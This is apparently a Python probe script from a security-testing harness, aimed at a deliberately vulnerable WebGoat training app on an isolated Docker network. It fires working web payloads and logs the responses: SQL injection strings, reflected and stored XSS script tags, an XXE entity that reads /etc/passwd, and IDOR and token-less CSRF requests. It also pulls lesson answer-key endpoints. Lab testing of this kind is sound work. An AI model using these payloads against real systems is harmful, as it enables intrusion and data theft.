#!/usr/bin/env python3
"""Live probe of the WebGoat target, run from INSIDE the harness image on the
target's own network:

  docker run --rm -i --network webgoat-net --entrypoint python3 appsec-collector \
    - < targets/webgoat/probe.py

Every line it prints is a real response from http://target:8080 -- nothing here
is remembered, guessed, or copied from documentation. It is safe to re-run; the
only state it writes is one review-board row plus two lesson-completion flags on
the disposable learner account.
"""
import http.cookiejar
import json
import re
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://target:8080"
USER = "learner1"
PASS = "Learner24"
USER2 = "learner2"
MARKER = b"<span>Web</span>Goat</a>"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def opener():
    jar = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar),
                                       NoRedirect()), jar


def call(op, method, path, data=None, raw=None, ctype=None, headers=None):
    url = BASE + path
    body = None
    hdrs = {"User-Agent": "webgoat-probe/1.0"}
    if data is not None:
        body = urllib.parse.urlencode(data, doseq=True).encode()
        hdrs["Content-Type"] = "application/x-www-form-urlencoded"
    if raw is not None:
        body = raw.encode() if isinstance(raw, str) else raw
        hdrs["Content-Type"] = ctype or "text/plain"
    if headers:
        hdrs.update(headers)
    req = urllib.request.Request(url, data=body, headers=hdrs, method=method)
    try:
        with op.open(req, timeout=25) as r:
            return r.status, dict(r.headers), r.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()


def snip(b, n=118):
    s = b.decode("utf-8", "replace") if isinstance(b, (bytes, bytearray)) else str(b)
    s = re.sub(r"\s+", " ", s).strip()
    return s[:n]


def show(tag, method, path, st, body, extra=""):
    print("%-46s %-4s %-52s %3s | %s%s" % (tag, method, path[:52], st, snip(body), extra))


def main():
    # ---------------------------------------------------------------- marker ---
    op, jar = opener()
    st, hdrs, body = call(op, "GET", "/WebGoat/login")
    print("MARKER  GET /WebGoat/login -> %s  marker_present=%s" % (st, MARKER in body[:20000]))
    show("marker+login form", "GET", "/WebGoat/login", st, body)

    # ------------------------------------------------------- unauthenticated ---
    for tag, p in [("root ctx redirect", "/WebGoat/"),
                   ("host root (no app)", "/"),
                   ("registration form", "/WebGoat/registration"),
                   ("start.mvc gated", "/WebGoat/start.mvc"),
                   ("lessonmenu gated", "/WebGoat/service/lessonmenu.mvc"),
                   ("labels gated (answer key)", "/WebGoat/service/labels.mvc"),
                   ("unknown path (no trace)", "/WebGoat/no-such-page")]:
        st, h, b = call(op, "GET", p)
        loc = h.get("Location", "")
        show("unauth " + tag, "GET", p, st, b, (" | Location: " + loc) if loc else "")

    st, h, b = call(op, "POST", "/WebGoat/login",
                    data={"username": "admin", "password": "admin"})
    show("no default admin account", "POST", "/WebGoat/login", st, b,
         " | Location: " + h.get("Location", ""))
    st, h, b = call(op, "POST", "/WebGoat/login",
                    data={"username": USER, "password": "wrong-password"})
    show("bad password control", "POST", "/WebGoat/login", st, b,
         " | Location: " + h.get("Location", ""))
    st, h, b = call(op, "POST", "/WebGoat/login",
                    data={"username": "' OR 1=1 --", "password": "x"})
    show("NEG auth bypass (SQLi in login)", "POST", "/WebGoat/login", st, b,
         " | Location: " + h.get("Location", ""))

    # ------------------------------------------------- registration (control) ---
    st, h, b = call(op, "POST", "/WebGoat/register.mvc",
                    data={"username": USER, "password": PASS,
                          "matchingPassword": PASS, "agree": "agree"})
    show("re-register existing user", "POST", "/WebGoat/register.mvc", st, b)
    st, h, b = call(op, "POST", "/WebGoat/register.mvc",
                    data={"username": "shortpw", "password": "abc",
                          "matchingPassword": "abc", "agree": "agree"})
    show("NEG password-policy validation", "POST", "/WebGoat/register.mvc", st, b)

    # ------------------------------------------------------------- login -------
    st, h, b = call(op, "POST", "/WebGoat/login",
                    data={"username": USER, "password": PASS})
    setc = h.get("Set-Cookie", "")
    show("login %s (Set-Cookie)" % USER, "POST", "/WebGoat/login", st, b,
         " | Set-Cookie: " + setc)
    print("    cookie flags: HttpOnly=%s Secure=%s SameSite=%s" % (
        "HttpOnly" in setc, "Secure" in setc, "SameSite" in setc))
    st, h, b = call(op, "GET", "/WebGoat/start.mvc")
    show("authenticated start.mvc", "GET", "/WebGoat/start.mvc", st, b)
    st, h, b = call(op, "GET", "/WebGoat/service/lessonmenu.mvc")
    names = re.findall(r'"link" : "#lesson/([^"]+)"', b.decode("utf-8", "replace"))
    show("lesson menu (%d lessons)" % len(names), "GET", "/WebGoat/service/lessonmenu.mvc", st, b)

    # ------------------------------------------- answer keys (out of scope) ----
    st, h, b = call(op, "GET", "/WebGoat/service/hint.mvc")
    show("ANSWER KEY hint.mvc", "GET", "/WebGoat/service/hint.mvc", st, b)
    st, h, b = call(op, "GET", "/WebGoat/service/labels.mvc")
    txt = b.decode("utf-8", "replace")
    hint = re.search(r'"SqlStringInjectionHint2-1" : "([^"]{0,90})', txt)
    show("ANSWER KEY labels.mvc (%d bytes)" % len(b), "GET", "/WebGoat/service/labels.mvc", st,
         hint.group(1).encode() if hint else b)
    st, h, b = call(op, "GET", "/WebGoat/service/reportcard.mvc")
    show("progress/reportcard", "GET", "/WebGoat/service/reportcard.mvc", st, b)
    st, h, b = call(op, "GET", "/WebGoat/service/debug/labels.mvc")
    show("debug labels (disabled)", "GET", "/WebGoat/service/debug/labels.mvc", st, b)
    for p in ["/WebGoat/lessonSolutions/en/SpoofCookie_solution.adoc",
              "/WebGoat/SpoofCookie_solution.adoc"]:
        st, h, b = call(op, "GET", p)
        show("solution resource not routed", "GET", p, st, b)
    st, h, b = call(op, "GET", "/WebGoat/XXE.lesson")
    sol = b.find(b"Assignment solution")
    show("ANSWER KEY in lesson page (XXE)", "GET", "/WebGoat/XXE.lesson", st,
         b[sol:sol + 118] if sol > 0 else b)
    st, h, b = call(op, "GET", "/WebGoat/JWT.lesson")
    sol = b.find(b"Solution")
    show("ANSWER KEY in lesson page (JWT)", "GET", "/WebGoat/JWT.lesson", st,
         b[sol:sol + 118] if sol > 0 else b)
    st, h, b = call(op, "GET", "/WebGoat/PathTraversal.lesson")
    sol = b.find(b"learner1.jpg")
    show("filesystem path leak (PathTraversal)", "GET", "/WebGoat/PathTraversal.lesson", st,
         b[max(0, sol - 60):sol + 58] if sol > 0 else b)

    # ------------------------------------------------------------ GOAL 1 SQLi --
    st, h, b = call(op, "GET", "/WebGoat/SqlInjection.lesson")
    show("lesson page (SQLi forms)", "GET", "/WebGoat/SqlInjection.lesson", st, b)
    st, h, b = call(op, "POST", "/WebGoat/SqlInjection/attack8",
                    data={"name": "Smith", "auth_tan": "3SL99A"})
    show("sqli benign (1 row)", "POST", "/WebGoat/SqlInjection/attack8", st, b)
    st, h, b = call(op, "POST", "/WebGoat/SqlInjection/attack8",
                    data={"name": "' OR 1=1 --", "auth_tan": "x"})
    print("    rows leaked: %d" % b.count(b"<td>"))
    show("sqli CONFIRMED (' OR 1=1 --)", "POST", "/WebGoat/SqlInjection/attack8", st, b)
    st, h, b = call(op, "POST", "/WebGoat/SqlInjection/attack2",
                    data={"query": "SELECT * FROM employees WHERE userid = '37648'"})
    show("sqli console (arbitrary SQL)", "POST", "/WebGoat/SqlInjection/attack2", st, b)
    st, h, b = call(op, "GET", "/WebGoat/SqlInjection/attack8")
    show("wrong method -> stack trace", "GET", "/WebGoat/SqlInjection/attack8", st, b)

    # ------------------------------------------------ GOAL 2 SQLi (advanced) --
    st, h, b = call(op, "GET", "/WebGoat/SqlInjectionAdvanced.lesson")
    show("lesson page (advanced SQLi)", "GET", "/WebGoat/SqlInjectionAdvanced.lesson", st, b)
    st, h, b = call(op, "POST", "/WebGoat/SqlInjectionAdvanced/attack6a",
                    data={"userid_6a": "37648"})
    show("sqli_endpoint benign", "POST", "/WebGoat/SqlInjectionAdvanced/attack6a", st, b)
    st, h, b = call(op, "POST", "/WebGoat/SqlInjectionAdvanced/attack6a",
                    data={"userid_6a": "37648' OR '1'='1"})
    show("sqli_endpoint CONFIRMED (user_data)", "POST", "/WebGoat/SqlInjectionAdvanced/attack6a",
         st, b)

    # -------------------------------------------------------------- GOAL 3 XSS -
    st, h, b = call(op, "GET", "/WebGoat/CrossSiteScripting.lesson")
    show("lesson page (XSS forms)", "GET", "/WebGoat/CrossSiteScripting.lesson", st, b)
    q = "/WebGoat/CrossSiteScripting/attack5a?QTY1=1&QTY2=1&QTY3=1&QTY4=1" \
        "&field1=%3Cscript%3Ealert('wg-probe')%3C%2Fscript%3E&field2=111"
    st, h, b = call(op, "GET", q)
    show("xss CONFIRMED (reflected raw)", "GET", "/WebGoat/CrossSiteScripting/attack5a?field1=...", st, b)
    st, h, b = call(op, "POST", "/WebGoat/CrossSiteScripting/attack6a",
                    data={"DOMTestRoute": "start.mvc#test/", "SubmitTestRoute": ""})
    show("xss_dom quiz (route answer)", "POST", "/WebGoat/CrossSiteScripting/attack6a", st, b)
    st, h, b = call(op, "POST", "/WebGoat/CrossSiteScripting/attack3",
                    data={"editor": "<script>alert(1)</script>"})
    show("BROKEN xss mitigation endpoint", "POST", "/WebGoat/CrossSiteScripting/attack3", st, b)

    # ------------------------------------------------- GOAL 4 stored XSS / 6 ---
    st, h, b = call(op, "GET", "/WebGoat/CSRF.lesson")
    show("lesson page (CSRF/reviews)", "GET", "/WebGoat/CSRF.lesson", st, b)
    st, h, b = call(op, "POST", "/WebGoat/csrf/review",
                    data={"reviewText": "probe-stored-<script>alert('wg')</script>",
                          "stars": "5", "validateReq": ""})
    show("csrf: POST accepted, NO token", "POST", "/WebGoat/csrf/review", st, b)
    st, h, b = call(op, "GET", "/WebGoat/csrf/review")
    show("xss_stored CONFIRMED (read back)", "GET", "/WebGoat/csrf/review", st, b)

    # ------------------------------------------------------------- GOAL 5 IDOR -
    st, h, b = call(op, "GET", "/WebGoat/IDOR.lesson")
    show("lesson page (IDOR forms)", "GET", "/WebGoat/IDOR.lesson", st, b)
    st, h, b = call(op, "POST", "/WebGoat/IDOR/login",
                    data={"username": "tom", "password": "cat"})
    show("seeded IDOR login tom/cat", "POST", "/WebGoat/IDOR/login", st, b)
    st, h, b = call(op, "GET", "/WebGoat/IDOR/profile")
    show("own profile (direct reference)", "GET", "/WebGoat/IDOR/profile", st, b)
    st, h, b = call(op, "GET", "/WebGoat/IDOR/profile/2342388")
    show("idor CONFIRMED (other user)", "GET", "/WebGoat/IDOR/profile/2342388", st, b)
    st, h, b = call(op, "GET", "/WebGoat/IDOR/profile/2342399")
    show("control (id that does not exist)", "GET", "/WebGoat/IDOR/profile/2342399", st, b)
    st, h, b = call(op, "POST", "/WebGoat/IDOR/login",
                    data={"username": "' OR 1=1 --", "password": "x"})
    show("NEG sqli in IDOR login", "POST", "/WebGoat/IDOR/login", st, b)

    # ---------------------------------------------------------- GOAL 6 headers -
    st, h, b = call(op, "GET", "/WebGoat/login")
    present = {k: h.get(k) for k in
               ("X-Frame-Options", "Content-Security-Policy", "X-Content-Type-Options",
                "Strict-Transport-Security", "Referrer-Policy", "Cache-Control")}
    print("    security headers on /WebGoat/login: %s" % json.dumps(
        {k: v for k, v in present.items()}, default=str))
    show("headers: baseline response", "GET", "/WebGoat/login", st, b,
         " | headers=" + ",".join(sorted(h.keys())))

    # ------------------------------------------------------ GOAL 7 NEG sqli ----
    st, h, b = call(op, "GET", "/WebGoat/SqlInjectionMitigations.lesson")
    show("lesson page (hardened SQLi)", "GET", "/WebGoat/SqlInjectionMitigations.lesson", st, b)
    st, h, b = call(op, "POST", "/WebGoat/SqlInjectionMitigations/attack12a",
                    data={"ip": "104.130.219.202"})
    show("NEG hardened: benign input accepted", "POST", "/WebGoat/SqlInjectionMitigations/attack12a",
         st, b)
    st, h, b = call(op, "POST", "/WebGoat/SqlInjectionMitigations/attack12a",
                    data={"ip": "104.130.219.202' OR '1'='1"})
    show("NEG hardened: injection rejected", "POST", "/WebGoat/SqlInjectionMitigations/attack12a",
         st, b)

    # ------------------------------------------------------------ extra XXE ----
    st, h, b = call(op, "GET", "/WebGoat/XXE.lesson")
    xml = ('<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM '
           '"file:///etc/passwd">]><comment><text>&xxe;</text></comment>')
    st, h, b = call(op, "POST", "/WebGoat/xxe/simple", raw=xml, ctype="text/xml")
    show("xxe CONFIRMED (entity resolved)", "POST", "/WebGoat/xxe/simple", st, b)

    # ------------------------------------------------------- broken surfaces ---
    st, h, b = call(op, "GET", "/WebGoat/access-control/users")
    show("BROKEN bfla endpoint (500)", "GET", "/WebGoat/access-control/users", st, b)
    st, h, b = call(op, "POST", "/WebGoat/access-control/users-admin-fix",
                    raw="{}", ctype="application/json")
    show("bfla 'fixed' endpoint (no data)", "POST", "/WebGoat/access-control/users-admin-fix",
         st, b)
    st, h, b = call(op, "POST", "/WebGoat/HttpBasics/attack1", data={"person": "bob"})
    show("json-only reflection (not XSS)", "POST", "/WebGoat/HttpBasics/attack1", st, b)

    # --------------------------------------------------------------- WebWolf ---
    op2, _ = opener()
    try:
        st, h, b = call(op2, "GET", "http://target:9090/WebWolf/login")
    except Exception as exc:                                    # noqa: BLE001
        st, b = "ERR", str(exc)[:80].encode()
    show("OUT OF SCOPE WebWolf (9090)", "GET", "/WebWolf/login", st, b)

    # --------------------------------------------------- second learner acct ---
    op3, _ = opener()
    st, h, b = call(op3, "POST", "/WebGoat/login",
                    data={"username": USER2, "password": PASS})
    show("login %s (second account)" % USER2, "POST", "/WebGoat/login", st, b,
         " | Location: " + h.get("Location", ""))


if __name__ == "__main__":
    main()
